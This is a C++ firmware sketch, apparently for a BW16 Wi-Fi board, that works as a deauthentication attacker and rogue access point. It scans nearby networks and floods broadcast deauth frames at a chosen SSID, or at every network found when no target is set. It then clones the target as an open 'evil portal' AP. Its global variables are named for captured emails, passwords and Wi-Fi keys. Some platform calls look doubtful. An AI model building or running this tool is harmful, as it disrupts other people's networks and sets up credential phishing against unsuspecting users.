#include <WiFi.h>
#include <FlashStorage.h>
#include <vector>

// ==============================================
//              CONFIGURATION
// ==============================================
#define DEAUTH_REASON 2          // Reason code: Previous auth invalid
#define SCAN_INTERVAL 30000      // 30 seconds between scans
#define CONFIG_PASSWORD "admin"  // Settings page password
#define MAX_DEAUTH_FRAMES 10     // Frames per target per loop
#define LOG_FILE "/logs.txt"     // Log file path

// Global States
String targetSSID = "";
String capturedEmail = "";
String capturedPassword = "";
String capturedWiFiPassword = "";
bool isDeauthing = false;
bool isCloning = false;

// Network Struct
struct WiFiNetwork {
  String ssid;
  uint8_t bssid[6];
  int channel;
  int rssi;
  bool is5GHz;
};
std::vector<WiFiNetwork> networks;

// ==============================================
//              LOGGING SYSTEM
// ==============================================
void initializeLogs() {
  if (!FlashStorage.begin()) {
    Serial.println("Failed to initialize FlashStorage");
    return;
  }
  Serial.println("Logging system initialized");
}

void saveLog(const String &message) {
  File file = FlashStorage.open(LOG_FILE, FILE_WRITE);
  if (!file) return;
  
  unsigned long minutes = millis() / 60000;
  String logEntry = "[" + String(minutes) + "min] " + message;
  file.println(logEntry);
  file.close();
}

// ==============================================
//              CORE FUNCTIONALITY
// ==============================================
void startEvilPortal(const String &ssid, int channel) {
  WiFi.softAPdisconnect(true);
  delay(100);
  
  // Start AP on target channel
  WiFi.softAP(ssid.c_str(), NULL, channel);
  delay(100);
  
  Serial.println("[EVIL] Started cloned AP: " + ssid);
  saveLog("Started cloned AP: " + ssid);
}

void sendDeauth(const WiFiNetwork &net) {
  WiFi.setChannel(net.channel);
  
  // Construct deauthentication frame
  uint8_t packet[26] = {0};
  packet[0] = 0xC0; // Deauthentication frame type
  packet[1] = 0x00; // Flags
  memset(&packet[4], 0xFF, 6); // Broadcast
  memcpy(&packet[10], net.bssid, 6); // Source
  memcpy(&packet[16], net.bssid, 6); // BSSID
  packet[24] = DEAUTH_REASON; // Reason code

  // Send frames
  for (int i = 0; i < 5; i++) {
    WiFi.sendPacket(packet, sizeof(packet));
    delay(10);
  }
}

void scanNetworks() {
  int found = WiFi.scanNetworks();
  networks.clear();
  
  for (int i = 0; i < found; i++) {
    WiFiNetwork net;
    net.ssid = WiFi.SSID(i);
    WiFi.BSSID(i).getBytes(net.bssid, 6);
    net.channel = WiFi.channel(i);
    net.rssi = WiFi.RSSI(i);
    net.is5GHz = (net.channel >= 36); // Correct 5GHz detection
    networks.push_back(net);
  }
  
  Serial.printf("[SCAN] Found %d networks\n", networks.size());
  saveLog("Network scan completed: " + String(networks.size()) + " networks found");
}

// ==============================================
//              MAIN PROGRAM
// ==============================================
void setup() {
  Serial.begin(115200);
  initializeLogs();

  // Configure WiFi modes
  WiFi.mode(WIFI_AP_STA);
  
  // Start AP
  WiFi.softAP("BW16-Deauther", "12345678");
  Serial.println("AP Started: " + WiFi.softAPIP().toString());

  scanNetworks();
}

void loop() {
  static unsigned long lastScan = 0;
  
  if (millis() - lastScan > SCAN_INTERVAL) {
    scanNetworks();
    lastScan = millis();
  }

  if (isDeauthing) {
    for (const auto &net : networks) {
      if (net.ssid == targetSSID || targetSSID.isEmpty()) {
        WiFi.setChannel(net.channel);
        
        // Deauth
        for (int i = 0; i < MAX_DEAUTH_FRAMES; i++) {
          sendDeauth(net);
          delay(50);
        }

        // Clone AP
        if (isCloning) {
          WiFi.softAP(targetSSID.c_str(), NULL, net.channel);
        }
      }
    }
  }
}
